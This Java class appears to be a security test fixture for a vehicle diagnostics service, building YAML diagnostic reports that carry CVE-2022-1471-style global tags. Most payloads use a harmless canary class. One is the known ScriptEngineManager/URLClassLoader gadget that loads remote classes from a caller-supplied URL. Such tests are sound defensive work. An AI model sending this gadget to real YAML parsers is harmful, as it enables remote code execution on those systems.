package com.cvc.diagnostics.security;

/** CVE-2022-1471 style payloads: explicit global tags naming Java classes inside a diagnostic report. */
public final class UnsafeYamlPayloads {

    public static final String VIN = "SYNEV1AA1RA900101";

    private static final String HEADER = "reportId: DR-EVIL-0001\n"
            + "vin: " + VIN + "\n"
            + "capturedAt: \"2026-12-01T00:00:00Z\"\n";

    private UnsafeYamlPayloads() {
    }

    public static String canaryInSoftwareVersion() {
        return HEADER + "softwareVersion: !!com.cvc.diagnostics.security.ConstructionCanary [\"x\"]\n";
    }

    public static String canaryInTroubleCode() {
        return HEADER + "troubleCodes:\n  - code: !!com.cvc.diagnostics.security.ConstructionCanary [\"x\"]\n";
    }

    public static String canaryInBattery() {
        return HEADER + "battery: !!com.cvc.diagnostics.security.ConstructionCanary {}\n";
    }

    public static String canaryAsRoot() {
        return "!!com.cvc.diagnostics.security.ConstructionCanary {}\n";
    }

    public static String urlInSoftwareVersion(String url) {
        return HEADER + "softwareVersion: !!java.net.URL [\"" + url + "\"]\n";
    }

    /** Classic remote class-loading gadget: ScriptEngineManager scans the attacker URL for engine factories. */
    public static String scriptEngineManager(String url) {
        return HEADER + "softwareVersion: !!javax.script.ScriptEngineManager "
                + "[!!java.net.URLClassLoader [[!!java.net.URL [\"" + url + "\"]]]]\n";
    }
}
